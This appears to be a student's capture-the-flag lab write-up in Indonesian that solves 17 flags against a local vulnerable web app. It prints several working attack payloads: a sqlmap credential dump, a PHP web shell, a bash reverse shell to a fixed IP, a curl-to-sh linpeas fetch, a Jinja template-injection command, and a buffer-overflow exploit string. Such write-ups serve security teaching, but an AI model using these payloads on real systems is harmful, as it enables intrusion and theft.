# Individual Task
## Identitas
Nama: Ellijah Darrellshane Suryanegara

NIM: 13522097

## Jawaban
### **Phase 1: Reconnaissance (Flags 1-3)**
- Flag 1

  Pertama-tama, run website pada localhost:80. Lalu, setelah website telah di-load, klik kanan pada website dan pilih menu inspect. Pada bar inspect yang muncul, pilih menu inspector dan flag pertama akan muncul pada body HTML di antara body container-mt-4 dan footer.

  ![Flag1](images/flag1.png)

- Flag 2

  Sesuai dengan arahan pada task, flag kedua disembunyikan pada HTTP header. Untuk memunculkan HTTP header, kita bisa menggunakan command `curl -I http://localhost:80` pada Windows Command Prompt.

  ![Flag2](images/flag2.png)

- Flag 3
  
  Untuk mengetahui port alternatif yang dapat diakses, kita bisa menggunakan nmap melalui command `nmap localhost`

  ![nmap](images/flag3_nmap.png)
  
  Setelah mengetahui bahwa port 8080 terbuka dan menyediakan service http-proxy, kita bisa mengakses `localhost:8080`

  Setelah membuka `localhost:8080`, kita akan mendapatkan tampilan website. Lalu, kita bisa mendapatkan flag 3 pada bagian bawah website

  ![Flag3](images/flag3.png)

### **Phase 2: Web Enumeration (Flag 4)**
- Flag 4
  
  Dengan hint berupa administrator panel, langkah pertama yang saya coba lakukan adalah mengakses `localhost/administrator` pada default port 80. Namun, yang dimunculkan adalah page not found.

  ![NotFound](images/not_found.png)

  Setelah dicoba kembali dengan port 8080 pada `localhost:8080/administrator` barulah muncul page login dengan flag 4 terletak pada bagian bawah page

  ![Flag4](images/flag4.png)

### **Phase 3: SQL Injection (Flags 5-7)**
- Flag 5

  Ketika kita membuka detail buku, kita mendapatkan bahwasanya detail diakses dengan URL (http://localhost/detail.php?id=1). 
  
  ![DetailPage](images/detail.png)
  
  Untuk menguji apakah `id=1` langsung di-inject ke SQL, kita bisa dengan sengaja membuat error dengan menambahkan karakter random pada parameter id seperti `id=1$`

  ![Flag5](images/flag5.png)

- Flag 6

  Sesuai dengan hint yang diberikan, kita sekarang akan mencoba melakukan ekstraksi informasi dari database dengan menggunakan tools sqlmap.

  Kita hanya perlu run command `python3 sqlmap.py -u "http://localhost:80/detail.php?id=1" --dbs --batch`

  Command ini menjalankan alat sqlmap untuk memindai celah keamanan SQL injection pada URL target (http://localhost:80/detail.php?id=1) secara otomatis tanpa meminta input pengguna (karena opsi --batch). Jika celah ditemukan pada parameter id, alat ini akan langsung mengambil dan menampilkan daftar nama seluruh database yang ada di dalam sistem manajemen database server tersebut (karena opsi --dbs).

  Didapatkan output sebagai berikut
  ![VulnerableDB](images/vulnerable_database.png)

  Lalu, kita coba extract informasi dari administrator database dengan melakukan dump dengan perintah `python3 sqlmap.py -u "http://localhost:80/detail.php?id=1" -D administrator --dump --batch`

  Didapatkan flag 6 sebagai berikut
  ![flag6](images/flag6.png)

- Flag 7

  Bersamaan dengan flag 6, kita juga mendapatkan informasi mengenai username dan password admin ketika melakukan dump administrator database.
  ![adminpw](images/admin_pw.png)

  Kita hanya perlu memasukan informasi username dan password tersebut ke page administrator yang telah kita temukan bersamaan dengan flag 4.

  Flag 7 akan kita temukan di bagian bawah page
  ![flag7](images/flag7.png)

### **Phase 4: Post-Exploitation (Flags 8-9)**
- Flag 8

  Dengan akses admin yang kita dapatkan sembari mencari flag 7, kita bisa upload file buku sendiri melalui page `/administrator/ `

  ![input](images/input.png)

  Lalu, setelah kita sudah upload book, kita coba akses data buku yang baru saja kita upload. Pilih entry baru yang baru saja kita input, lalu klik kanan pada image. Pilih open image in a new tab. Kita akan diarahkan pada page `http://localhost:8080/administrator/uploads/[hash_gambar].png`

  Kemudian, kita coba manfaatkan upload gambar untuk upload malicious PHP file yang kita miliki. Anggap saja kita memiliki file `test.php` dengan konten
  ```php
  <?php system($_GET["command"]); ?>
  ```

  Dengan file ini, kita bisa menjalankan system command via URL parameter.

  Kita coba buka kembali entry buku dengan image upload berupa php file yang kita miliki. Lalu, langkah yang sama dengan klik kanan image > open image in a new  tab. Kita akan diarahkan ke  `http://localhost:8080/administrator/uploads/[hash_script].php`

  Jalankan command berikut untuk mendapat list /flag directory
  ```bash
  curl "http://localhost:80/administrator/uploads/[YOUR_HASH].php?command=ls%20-lah%20/flag"
   ```

  Lalu, kita buka file user.txt
  ```bash
  curl "http://localhost:80/administrator/uploads/[YOUR_HASH].php?command=cat%20/flag/user.txt"
   ```

  Kita dapatkan flag 8 sebagai berikut
  ![flag8](images/flag8.png)

- Flag 9

  Untuk mendapatkan akses ke root.txt, kita perlu privilege escalation terlebih dahulu.

  Pertama-tama, kita pasang dulu listener pada machine yang kita gunakan dengan `ncat -lvnp 1337`.

  Lalu, kita buat PHP File untuk reverse shell yang anggap saja kita namakan `reverse.php`
  ```php
   <?php system('bash -c "bash -i >& /dev/tcp/192.168.56.1/1337 0>&1"'); ?>
   ```

   Lalu, kita upload `reverse.php` melalui file upload pada page `/administrator`. Kita navigasi kembali ke page `localhost:80` dan buka image dengan klik kanan > open image in a new tab. Ini akan mengaktifkan script reverse.php sehingga listener kita memiliki direct terminal connection ke victim machine.

   ![terminalconnection](images/terminal_connection.png)

   Lalu, run `curl -k -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh` dan cek output dari linpeas.

   Kita menemukan bagian menarik tentang SUID berupa misconfigured file berupa `usr/bin/bahs`.

   ![SUID](images/bahs.png)

   Langkah selanjutnya adalah memanfaatkan misconfigured file `usr/bin/bahs` untuk mendapatkan root access.

   Kita navigasi dengan mengetik command `bin/bahs` lalu menjalankan perintah berikut untuk konfirmasi bahwa kita memiliki root access
   ```bash
   id #
   ```

   ![uid](images/uid.png)

   Setelah dikonfirmasi kita memiliki root access, kita hanya perlu menjalankan 
   ```bash
   cat /flag/root.txt #
   ```

   Kita dapatkan flag 9 sebagai berikut
   ![flag9](images/flag9.png)


### **Phase 5: SOC Analysis (Flags 10-12)**
- Flag 10

  Dengan root access yang telah kita miliki via langkah flag 9, kita hanya perlu menjalankan command
  ```bash
  cat /var/log/apache2/access.log #
  ```

  Kita dapatkan flag 10 sebagai berikut
  ![flag10](images/flag10.png)

- Flag 11

  Dengan root access yang telah kita miliki via langkah flag 9, kita hanya perlu menjalankan command
  ```bash
  cat /root/.bash_history #
  ```

  Kita dapatkan flag 11 sebagai berikut
  ![flag11](images/flag11.png)

- Flag 12
  
  Dengan root access yang telah kita miliki via langkah flag 9, kita hanya perlu menjalankan command
  ```bash
  cat /root/.bashrc #
  ```

  Kita dapatkan flag 12 sebagai berikut
  ![flag12](images/flag12.png)

### **Phase 6: Network Pivoting (Flags 13-14)**
- Flag 13

  Sebagai lanjutan dari root access yang sudah kita miliki, kita bisa coba scan internal service. Pertama-tama, kita cari tahu dulu IP address dari root service dengan
  ```bash
  hostname -I
  ```

  Lalu, kita gunakan IP tersebut untuk scan network
  ```bash
  for i in {1..5}; 
  do echo "Testing 172.19.0.$i on Port 5000..."; 
  curl -m 1 http://172.19.0.$i:5000 -I 2>/dev/null && echo ">>> TARGET DITEMUKAN: 172.19.0.$i <<<"; done #
  ```

  Setelah sudah kita dapatkan, kita hanya perlu akses internal service tersebut melalui curl
  ```bash
  curl http://172.19.0.3:5000/ #
  ```

  ![flag13](images/flag13.png)

- Flag 14

  Memanfaatkan query parameter pada URL internal service tersebut, kita bisa menjalankan command berikut untuk memunculkan flag 14
  ```bash
  curl -g "http://172.19.0.3:5000/?name={{request.application.__globals__.__builtins__.__import__('os').popen('cat+/flag.txt').read()}}" #
  ```
  ![flag14](images/flag14.png)

### **Phase 7: Binary Exploitation (Flags 15-17)**
- Flag 15

  Pada page administrator, download file binary dengan menekan tombol dengan tulisan `Download Binary for MBPTL Internal Service`

  Setelah file tersebut didapatkan, kita hanya perlu run command
  ```bash
  strings main | grep -A 6 "MBPTL"
  ```

  Flag 15 didapatkan sebagai berikut

  ![flag15](images/flag15.png)

  Alternatifnya kita juga bisa memeriksa manual dan membuang sampah secara manual pula dengan membuka flag langsung pada notepad

  ![flag15manual](images/flag15_manual.png)

- Flag 16

  Kita scan dulu IP address yang menyediakan service pada port binary service (port 31337)

  ```bash
  for i in {1..5}; do echo "Cek 172.19.0.$i...";
  curl -v telnet://172.19.0.$i:31337 -m 1 2>&1 | grep "Connected" && echo ">>> KETEMU DI: 172.19.0.$i <<<"; 
  done #
  ```
  ![scanporttelnet](images/scan_port_telnet.png)

  Lalu, kita hanya perlu run command berikut untuk mendapatkan flag 16

  ```bash
  curl telnet://172.19.0.4:31337 #
  ```
  Flag 16 ditampilkan sebagai berikut

  ![flag16](images/flag16.png)

- Flag 17

  Kita hanya perlu overflow field name pada program yang dijalankan pada port 31337 untuk expose flag 17. Hal tersebut bisa dijalankan dengan command
  ```php
  php -r '$s=fsockopen("172.19.0.4",31337); while(!feof($s)){ $out=fgets($s); echo $out; if(strpos($out,"Name")!==false){ break; } } fwrite($s, str_repeat("A",136)."\xc6\x06\x40\x00\x00\x00\x00\x00"."\n"); sleep(1); fwrite($s, "cat flag.txt\n"); echo stream_get_contents($s);' #
  ```

  Flag 17 muncul sebagai berikut
  ![flag17](images/flag17.png)

### Youtube Link
https://youtu.be/rU3o8nfiJfg




